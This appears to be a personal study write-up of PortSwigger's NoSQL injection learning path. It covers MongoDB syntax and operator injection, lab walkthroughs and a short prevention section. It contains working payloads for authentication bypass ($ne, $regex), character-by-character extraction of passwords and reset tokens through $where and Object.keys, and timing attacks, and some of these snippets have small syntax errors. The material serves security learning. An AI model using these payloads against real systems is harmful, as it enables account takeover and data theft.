# NoSQL Injection — PortSwigger Web Security Academy

[🇮🇩 Read in Bahasa Indonesia](nosql-injection-id.md)

﷽

## What is that?

![nosql-injection](images/overview/nosql-injection.png)

This learning path covers the detection, exploitation, and prevention of NoSQL injection vulnerabilities. You'll explore the differences between NoSQL and SQL injection, learn how to perform NoSQL syntax injection, and how to use NoSQL operators to manipulate queries.

## What is NoSQL Injection?

NoSQL injection is a vulnerability where is able to interfere with the queries that an application makes to a NoSQL database. NoSQL injection may enable an attacker to:

- Bypass authentication or protection mechanisms.
- Extract or edit data.
- Cause a denial of service.
- Execute code on the server.

NoSQL databases store and retrieve data in a format other than traditional SQL relational tables. They use a wide range of query languanges instead of a universal standard like SQL, and have fewer relational constraints.

## Types of NoSQL Injection

There are two different types of NoSQL injection:

- Syntax injection - This occurs when you can break the NoSQL query syntax, enabling you to inject your own payload. The methodology is similar to that used in SQL injection. However the nature of the attack varies significantly, as NoSQL databases use a range of query languanges, types of query syntax, and different data structures.

- Operator injection - This occurs when you can use NoSQL query operators to manipulate queries.

In this topic, we'll look at how to test for NoSQL vulnerabilities in general, then focus on

### NoSQL Syntax Injection

You can potentially detect NoSQL injection vulnerabilities by attemping to break the query syntax. To do this, systematically test each input by submitting fuzz strings and special characters that trigger a database error or some other detectable behaviour if they're adequately sanitized or filtered by the application.

If you know the API languange of the target database, use special characters and fuzz strings that are relevant to that languange. Otherwise, use a variety of fuzz strings to target multiple API languanges.

#### Detecting Syntax Injection in MongoDB

Consider a shopping application that displays products in different categories. When the user selects the *Fizzy drinks* category, their browser requests the following URL:

```url
https://insecure-website.com/product/lookup?category=fizzy
```
This causes the application to send a JSON query to retrieve relevant products from the `product` collection in the MongoDB database:

```sql
this.category == 'fizzy'
```
To the whether the input may be vulnerable, submit a fuzz string in the value of the `category` parameter. An example string for MongoDB is:

```sql
' "`{
;$Foo}
$Foo \xYZ
```
Use this fuzz string to construct the following attack:

```url
https://insecure-website.com/product/lookup?category='%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00
```
If this causes a change from original response, this may indicate that use input isn't filtered or sanitized correctly.

>Note: NoSQL injection vulnerabilities can occur in a variety of contexts, and you need to adapt your fuzz strings accordingly. Otherwise, you may simply trigger validation errors that mean the application never executes your query.

In this example, we're injecting the fuzz string via the URL, so the string is URL-encoded. In some applications, you may need to inject your payload would become
*'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`*.

#### Determining Which Characters Are Processed

To determine which characters are interpreted as syntax by the application, you can inject individual characters. For example, you could submit `'`, which results in the following MongoDB query:

```sql
this.category == '''
```
If this causes a change from the original response, this may indicate that the `'` charater has broken the query syntax and caused a syntax error. You can confirm this by submitting a valid query string in the input, for example by escaping the quote:

```sql
this.category == '\''
```
If this doesnt't cause a syntax error, this may mean that the application is vulnerable to an injection attack.

#### Confirming Conditional Behavior

After detecting a vulnerability, the next step is to determine whether you can influence boolean conditions using NoSQL syntax.

To test this, send two requests, one with a false condition and one with a true condition. For example you could use the conditional statements `' && 0 && 'x` and `' && 1 && 'x` as follows:

```
https://insecure-website.com/product/lookup?category=fizzy'+%26%26+0+%26%26+'x
```
```
https://insecure-website.com/product/lookup?category=fizzy'+%26%26+1+%26%26+'x
```
If the application behaves differently, this suggests that the false condition impacts the query logic, but the true condition doesn't. This indicates that injecting this style of syntax impacts a server-side query.

#### Overriding Existing Conditions

Now that you have identified that you can influence boolean conditions, you can attempt to override existing conditions to exploit the vulnerability. For example, you can inject a JavaScript condition that alwayas evaluates to true, such as `'||'1'=='1`:
```url
https://insecure-website.com/product/lookup?category=fizzy%27%7c%7c%27%31%27%3d%3d%27%31
```
This results in the following MongoDB query:
```sql
this.category == 'fizzy'||'1'=='1'
```
As injected condition is always true, the modified query returns all items. This enables you to view all products in any category, including hidden or unknown categories.

> Warning: Take care when injecting a condition that always evaluates to true into a NoSQL query. Although this may be harmless in the initial context you're injecting into, it's common for applications to use data from a single request in multiple different queries. If an application uses it when updating or deleting data, for example, this can result in accidental data loss.

#### Overriding Existing Conditions - Continued

You could also add a null character after the category value. MongoDB may ignore all characters after character. This means that any additional conditions on the MongoDB query are ignored. For example, the query may have an addtional `this.released` restriction:

```sql
this.category == 'fizzy' && this.released == 1
```
The restriction `this.released == 1` is used to only show products that are released. For unreleased products, presumably `this.released == 0`.

In this case, an attacker could construct an attack as follows:

```url
https://insecure-website.com/product/lookup?category=fizzy'%00
```
This results in the following NoSQL query:

```sql
this.category == 'fizzy'\u000' && this.released == 1
```
If MongoDB ignores all characters after the null character, this removes the requirement for the released field to be set to 1. As a result, all products in the `fizzy` category are displayed, including unreleased products.

##### Lab: Detecting NoSQL Injection

The product category filter for this lab is powered by a MongoDB NoSQL database. It is vulnerable to NoSQL injection.

To solve the lab, perform a NoSQL injection attack that causes the application to display unreleased products.

<details>
<summary>Lab details, screenshots & walkthrough 0.1</summary>

**Screenshots:**

![Lab: Detecting NoSQL injection — not solved](images/lab-0.1-detecting-nosql-injection/01-open-labs-0.1.png)

![Shop — Gifts category filter](images/lab-0.1-detecting-nosql-injection/02-open-gift-parameter-0.1.png)

![Burp — send /filter request to Repeater](images/lab-0.1-detecting-nosql-injection/03-send-to-repeater-0.1.png)

![Repeater — test single quote (category=Gifts')](images/lab-0.1-detecting-nosql-injection/04-test-single-quote-0.1.png)

![Repeater — test '+' comment (category=Gifts'+')](images/lab-0.1-detecting-nosql-injection/05-test-plus-comment-0.1.png)

![Repeater — URL-encode '+' as %2b](images/lab-0.1-detecting-nosql-injection/06-url-encode-plus-0.1.png)

![Repeater — false boolean condition (' && 0 && 'x)](images/lab-0.1-detecting-nosql-injection/07-false-boolean-condition-0.1.png)

![Repeater — URL-encode the boolean payload](images/lab-0.1-detecting-nosql-injection/08-url-encode-payload-0.1.png)

![Repeater — true boolean condition returns results](images/lab-0.1-detecting-nosql-injection/09-true-boolean-condition-0.1.png)

![Repeater — always-true payload ('||1||')](images/lab-0.1-detecting-nosql-injection/10-always-true-payload-0.1.png)

![Burp — open response in browser](images/lab-0.1-detecting-nosql-injection/11-open-response-in-browser-0.1.png)

![Burp — copy response URL to browser](images/lab-0.1-detecting-nosql-injection/12-copy-response-url-0.1.png)

![Lab solved — all products displayed](images/lab-0.1-detecting-nosql-injection/13-lab-solved-0.1.png)

##### Tutorial

1. Open the lab and select the **Gifts** category.
2. Send `/filter?category=Gifts` to **Repeater**.
3. `category=Gifts'` → error response.
4. `category=Gifts'+'` → still error; URL-encode as `category=Gifts'%2b'` → normal page.
5. `category=Gifts' && 0 && 'x` (false) then `category=Gifts' && 1 && 'x` (true).
6. Override the filter with `category=Gifts'||1||'`.
7. All products (including unreleased) are displayed — **lab solved**.

##### Reference

<details>
<summary> Portswigger - NoSQL injection - Lab #1 Detecting NoSQL injection — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=Z1eaH0zi7mk
Purpose: Hello Hackers, in this video of Detecting NoSQL injection you will see how to exploit and discover NoSQL injection vulnerabilities in a lab from Web Security Academy powered by Portswigger 
</details>

</details>

### NoSQL Operator Injection

NoSQL databases often use query operators, which provide ways to specify conditions that data must meet to be included in the query results. Examples of MongoDB query operators include:

- `$where` - Matches documents that satisfy a JavaScript expression.
- `$ne` - Matches all values that are not equal to a specified value.
- `$in` - Matches all of the values specified in an array.
- `$regex` - Selects documents where values match a specified regular expression.

You may be able to inject query operators to manipulate NoSQL queries. To do this, systematically submit different operators into a range of user inputs, then review the responses for error messages or other changes.

#### Submitting Query Operators

In JSON messages, you can insert query operators as nested objects. For example, `{"username":"wiener"}` becomes `{"username":{"$ne":"invalid"}}`.

For URL-based inputs, you can insert query operators via URL parameters, For example, `username=wiener` becomes `username[$ne]=invalid`. If this doesn't work, you can try the following:

1. Convert the request method from `GET` to `POST`.
2. Change the `Content-Type` header to `application/json`.
3. Add JSON to the message body.
4. Inject query operators in the JSON.

>Note: You can use the Content Type Converter extension to automatically convert the request method and change a URL-encoded `POST` request to JSON.

#### Detecting Operator Injection in MongoDB

Consider a vulnerable application that accepts a username and password in the body of a `POST` request:

```json
{"username":"wiener", "password":"peter"}
```
Test each input with a range of operators. For example, to test whether the username input processes the query operator, you could try the following injection.

```json
{"username":{"$ne":"invalid"},"password":"peter"}
```
If the `$ne` operator is applied, this queries all users where the username is not equal to `invalid`.

If both the username and password inputs process the operator, it may be possible to bypass authentication using the following payload:

```json
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
```
This query returns all login credentials where both the username and password are not equal to `invalid`. As result, you're logged into the application as the first user in the collection.

To target an account, you can construct a payload that includes a known username, or a username that you've guessed. For example:

```json
{"username":{"$in":["admin","administrator","superadmin]},"password":{$ne":""}}
```

##### Lab: Exploiting NoSQL Operator Injection to Bypass Authentication

The login functionality for this lab is powered by a MongoDB NoSQL database. It is vulnerable to NoSQL injection using MongoDB operators.

<details>
<summary>Lab details, screenshots & walkthrough 0.2</summary>

To solve the lab, log into the application as the `administrator` user. You can log in to your own account using the following credentials `wiener:peter`.

**Screenshots:**

![Lab: Exploiting NoSQL operator injection to bypass authentication — not solved](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/01-open-labs-0.2.png)

![My Account — logged in as wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/02-login-as-wiener-0.2.png)

![Burp — send login request to Repeater](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/03-send-login-to-repeater-0.2.png)

![Repeater — login response Location shows wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/04-response-location-wiener-0.2.png)

![Repeater — $regex 'w' + $ne matches wiener](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/05-regex-w-ne-returns-wiener-0.2.png)

![Repeater — $regex 'a' returns unexpected records](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/06-regex-a-unexpected-records-0.2.png)

![Repeater — $regex 'ad' returns administrator](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/07-regex-ad-returns-admin-0.2.png)

![Repeater — redirect response for admin session](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/08-response-redirect-admin-0.2.png)

![Burp — show response in browser](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/09-open-response-in-browser-0.2.png)

![Lab solved — logged in as administrator](images/lab-0.2-exploiting-nosql-operator-injection-bypass-authentication/10-lab-solved-admin-login-0.2.png)

##### Tutorial

1. Log in as `wiener:peter`, send `POST /login` to **Repeater**.
2. Body: `{"username":"wiener","password":"peter"}`.
3. Inject operators: `{"username":{"$regex":"w"},"password":{"$ne":""}}` → `Location: /my-account?id=wiener`.
4. Target admin: `{"username":{"$regex":"ad"},"password":{"$ne":""}}`.
5. Right-click response → **Show response in browser**.
6. Logged in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> Portswigger - NoSQL injection - Lab #2 Exploiting NoSQL operator injection to bypass authentication — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=KaCUvVIOXvE
Purpose: Hello Hackers, in this video of Exploiting NoSQL operator injection to bypass authentication you will see how to exploit and discover NoSQL injection vulnerabilities in a lab from Web Security Academy powered by Portswigger 
</details>

</details>

### Exploiting Syntax Injection to Extract Data

In many NoSQL databases, some query operators or functions can run limited JavaScript code, such as MongoDB's `$where` operator and `mapReduce()` function. This means that, if a vulnerable application uses these operators or functions, the database may evaluate the JavaScript as part of the query. You may therefore be able to use JavaScript functions to extract data from database.

#### Exfiltrating Data in MongoDB

Consider a vulnerable application that allows users to look up other registered usernames and displays their role. This triggers a request to the URL:

```url
https://insecure-website.com/user/lookup?username=admin
```
This results in the following NoSQL query of the `users` collection:

```JavaScript
{"$where":"this.username == 'admin'"}
```
As the query the `$where` operator, you can attempt to inject JavaScript functions into this query so that it returns sensitive data. For example, you could send the following payload:

```JavaScript
admin' && this.password[0] == 'a' || 'a'=='b
```
This returns the first character of the user's password string, enabling you to extract the password character by character. You could also use the JavaScript `match()` fuction to extract information. For example, the following payload enables you to identify whether the password contains digits:

```JavaScript
admin' && this.password.match(/\d) || 'a'=='b
```

#### Identifying Field Names

Because MongoDB handles semi-structed data that doesn't require a fixed schema, you may need to identify valid fields in the collection before you can extract data using JavaScript injection.

For example, to identify whether the MongoDB database contains a `password` field, you could submit the following payload:

```url
https://insecure-website.com/user/lookup?username=admin'+%26%26+this.password!%3d'
```

Send the payload again for an existing field and for a field that doens't exist. In this example, you know that the `username` field exists, so you could send the following payloads:

```JavaScript
admin' && this.username!='
admin' && this.foo!='
```
If the `password` field exists, you'd expect the response to be identical to the response for the existing field (`username`), but different to the response for the field that doesn't exist (`foo`).

#### Identifying Field Names - Continued

If you want to test different field names, you could perform a dictionary attack, by using a wordlist to cycle through potential field names.

>Note: You can alternatively NoSQL operator injection to extract field names character by character. This enables you to identify field names without having to guess or perform a dictionary attack. We'll teach you how to do this in the next section.

##### Lab: Exploiting NoSQL Injection to Extract Data

The user lookup functionality for this lab is powered by a MongoDB noSQL database. It is vulnerable to NoSQL injection.

<details>
<summary>Lab details, screenshots & walkthrough 0.3</summary>

To solve the lab, extract the password for the `administrator` user, then log in to their account. You can log in to your own account using the following credentials `wiener:peter`.

>Note: The password only uses lowercase letters.

**Screenshots:**

![Lab: Exploiting NoSQL injection to extract data — not solved](images/lab-0.3-exploiting-nosql-injection-extract-data/01-open-lab-0.3.png)

![My Account — logged in as wiener](images/lab-0.3-exploiting-nosql-injection-extract-data/02-login-wiener-my-account-0.3.png)

![Burp — user lookup request for wiener](images/lab-0.3-exploiting-nosql-injection-extract-data/03-user-lookup-wiener-request-0.3.png)

![Repeater — lookup administrator returns user details](images/lab-0.3-exploiting-nosql-injection-extract-data/04-lookup-administrator-response-0.3.png)

![Repeater — single quote causes error](images/lab-0.3-exploiting-nosql-injection-extract-data/05-single-quote-error-0.3.png)

![Repeater — URL-encoded '+' restores valid response](images/lab-0.3-exploiting-nosql-injection-extract-data/06-url-encoded-plus-bypass-0.3.png)

![Repeater — false boolean condition returns no user](images/lab-0.3-exploiting-nosql-injection-extract-data/07-false-boolean-condition-0.3.png)

![Repeater — true boolean condition returns administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/08-true-boolean-condition-0.3.png)

![Repeater — test password length > 1](images/lab-0.3-exploiting-nosql-injection-extract-data/09-password-length-greater-than-1-0.3.png)

![Intruder — Sniper setup for password length](images/lab-0.3-exploiting-nosql-injection-extract-data/10-intruder-password-length-setup-0.3.png)

![Intruder — password length results](images/lab-0.3-exploiting-nosql-injection-extract-data/11-intruder-password-length-results-0.3.png)

![Intruder — password length match response](images/lab-0.3-exploiting-nosql-injection-extract-data/12-password-length-match-response-0.3.png)

![Intruder — password length no-match response](images/lab-0.3-exploiting-nosql-injection-extract-data/13-password-length-no-match-response-0.3.png)

![Repeater — test password character at index 0](images/lab-0.3-exploiting-nosql-injection-extract-data/14-test-password-char-index-0-0.3.png)

![Intruder — Cluster bomb positions](images/lab-0.3-exploiting-nosql-injection-extract-data/15-cluster-bomb-positions-0.3.png)

![Intruder — Cluster bomb charset payload](images/lab-0.3-exploiting-nosql-injection-extract-data/16-cluster-bomb-charset-payload-0.3.png)

![Intruder — select Cluster bomb attack type](images/lab-0.3-exploiting-nosql-injection-extract-data/17-select-cluster-bomb-attack-0.3.png)

![Python — extraction script (part 1)](images/lab-0.3-exploiting-nosql-injection-extract-data/18-python-extraction-script-0.3.png)

![Python — extraction script (part 2)](images/lab-0.3-exploiting-nosql-injection-extract-data/19-python-extraction-script-part-2-0.3.png)

![Python — script output extracts password](images/lab-0.3-exploiting-nosql-injection-extract-data/20-python-script-output-password-0.3.png)

![Intruder — character extraction results](images/lab-0.3-exploiting-nosql-injection-extract-data/21-intruder-char-extraction-results-0.3.png)

![Login — as administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/22-login-as-administrator-0.3.png)

![Lab solved — logged in as administrator](images/lab-0.3-exploiting-nosql-injection-extract-data/23-lab-solved-administrator-0.3.png)

##### Tutorial

1. Log in as `wiener:peter`, open **My account**, send the user lookup to **Repeater**.
2. Set `user=administrator` to see the leaked role.
3. `user=administrator'` → error; `user=administrator'%2b'` → normal.
4. Length: `user=administrator'+%26%26+this.password.length+>+1+||+'a'%3d%3d'b` (true), `>+8` (false) → length 8.
5. Chars: `user=administrator'+%26%26+this.password[0]%3d%3d'w+||+'a'%3d%3d'b` → `w`, then `[1]=l`, `[2]=n`, `[3]=p`, `[4]=q`, `[5]=p`, `[6]=h`, `[7]=m`.
6. Password = `wlnpqphm`.
7. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> Portswigger - NoSQL injection - Lab #3 Exploiting NoSQL injection to extract data — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=tyRjEuj8sf4
Purpose: Hello Hackers, in this video of Exploiting NoSQL injection to extract data you will see how to exploit and discover NoSQL injection vulnerabilities in a lab from Web Security Academy powered by Portswigger 
</details>

</details>

### Exploiting NoSQL Operator Injection to Extract Data

Even if the original query doesn't use any operators that enable you to run arbitrary JavaScript, you may be able to inject one of these operators yourself. You can then use boolean conditions to determine whether the application executes any JavaScript that you inject via this operator.

#### Injecting Operators in MongoDB

Consider a vulnerable application that accepts username and password in the body of a `POST` request:

```json
{
    "username":"wiener,
    "password":"peter"
}
```
To test whether you can inject operators, you could try adding the `$where` operator as an additional parameter, then send one request where condition evaluates to false, and another that evaluates to true, For example:

```json
{
    "username":"wiener",
    "password":"peter",
    "$where":"1"
}
```
#### Extracting Field Names

If you have injected an operator that enables you to run JavaScript, you may be able to use the `keys()` method to extract the name of data fields. For example, you could submit the following payload:

```json
"$where":"Object.keys(this)[0].match('^.{0}a.*')"
```
This inspects the first data field in the user object and returns the first character of the field name. This enables you to extract the field name character by character.

#### Exfiltrating Data Using Operators

Alternatively, you may be able to extract data using operators that don't enable you to run JavaScript. For example, you may be able to use the `$regex` operator to extract data character by character.

Consider a vulnerable application that accepts a username and password in the body of a `POST` request. For example:

```json
{
    "username":"myuser",
    "password":"mypass"
}
```
You could start by testing whether the `$regex` operator is processed as follows:

```json
{
    "username":"admin",
    "password":{"$regex":"^.*"}}
}
```
If the response to this request is different to the one you receive when you submit an incorrect password, this indicates that the application may be vulnerable. You can use the `$regex` operator to extract data character by character. For example, the following payload checks whether the password begins with an `a`:

```json
{
    "username":"admin",
    "password":{"$regex":"^a.*"}}
}
```

##### Lab: Exploiting NoSQL Operator Injection to Extract Unknown Fields

The user lookup fuctionality for this lab is powered by a MongoDB NoSQL database. It is vulnerable to NoSQL injection.

<details>
<summary>Lab details, screenshots & walkthrough 0.4</summary>

To solve the lab, log in as `carlos`

>Tip: To solve the lab, you'll first need to exfiltrate the value of the password reset token for the user `carlos`.

**Screenshots:**

![Lab: Exploiting NoSQL operator injection to extract unknown fields — not solved](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/01-open-lab-0.4.png)

![Burp — send carlos login to Repeater](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/02-send-login-carlos-repeater-0.4.png)

![Repeater — $where false → invalid credentials](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/03-where-false-invalid-credentials-0.4.png)

![Repeater — $where true → account locked](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/04-where-true-account-locked-0.4.png)

![Forgot password — submit carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/05-forgot-password-carlos-0.4.png)

![Password reset — email confirmation](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/06-reset-email-confirmation-0.4.png)

![Python — enumerate keys, extract changePwd token](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/07-enumerate-keys-extract-changepwd-token-0.4.png)

![Burp — use changePwd token in forgot-password](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/08-use-changepwd-token-forgot-password-0.4.png)

![Set new password — carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/09-set-new-password-carlos-0.4.png)

![Login — carlos with new password](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/10-login-carlos-new-password-0.4.png)

![Lab solved — logged in as carlos](images/lab-0.4-exploiting-nosql-operator-injection-unknown-fields/11-lab-solved-carlos-0.4.png)

##### Tutorial

1. Send the `carlos` login to **Repeater**; body `{"username":"carlos","password":{"$ne":"test"},"$where":"0"}` → `Invalid username or password`.
2. `$where":"1"` → account locked (injection works).
3. Enumerate keys with `Object.keys(this)[N].match(...)` → `_id`, `username`, `password`, `email`, `changePwd`.
4. Brute-force the token: `this.changePwd.match('^.{N}a.*')` → `changePwd = c878182c04b6387f`.
5. Open `/forgot-password?changePwd=c878182c04b6387f`, set a new password.
6. Log in as `carlos` — **lab solved**.

##### Reference

<details>
<summary> Portswigger - NoSQL injection - Lab #4 Exploiting NoSQL operator injection to extract unknown field — Popo Hack</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=tyRjEuj8sf4
Purpose: Hello Hackers, in this video of Exploiting NoSQL injection to extract data you will see how to exploit and discover NoSQL injection vulnerabilities in a lab from Web Security Academy powered by Portswigger 
</details>

</details>

### Timing Based Injection

Sometimes triggering a database error doesn't cause a difference in the application's response. In this situation, you may still be able to detect and exploit the vulnerability by using JavaScript injection to trigger a conditional time delay.

To conduct timing-based NoSQL injection:

**Screenshots:**

![Wait response sleep(5000)](images/time-based/01-wait-response-sleep-5000.png)

![Response output with ~5 second delay (5184 ms)](images/time-based/02-response-delay-5184ms.png)

1. Load the page several times to determine a baseline loading time.
2. Insert a timing based payload into the input. A timing based payload causes an intentional delay in the response when executed. For example, `{"$where":"sleep(5000)"} causes an intentional delay of 5000 ms on successfull injection.
3. Identify whether the response loads will trigger a time delay if password beings with the letter `a`:

```json
admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'
admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'
```

### Preventing NoSQL Injection

The appropriate way to prevent NoSQL injection attaacks depends on the specific NoSQL technology in use. As such, we recomend reading the security documentation for your NoSQL database of choice. That said, the following broad guidelines will also help:

- Sanitize and validate user input, using an allowlist of accepted characters.
- Insert user input using parameterized queries instead of concatenating user input directly into the query.
- To prevent operator injection, apply an allowlist of accepted keys.

## Well done! You've completed NoSQL injection.

**NoSQL Injection (NoSQLi)**

This learning path introduces NoSQL Injection (NoSQLi), a web security vulnerability that affects applications using NoSQL databases. You have learned how to detect and exploit NoSQL Injection to bypass authentication, extract hidden data, manipulate application behavior, and understand essential techniques for securing applications against NoSQLi attacks.

[PortSwigger – NoSQL Injection Learning Path](https://portswigger.net/web-security/learning-paths/nosql-injection/)

**Status:** Completed ✓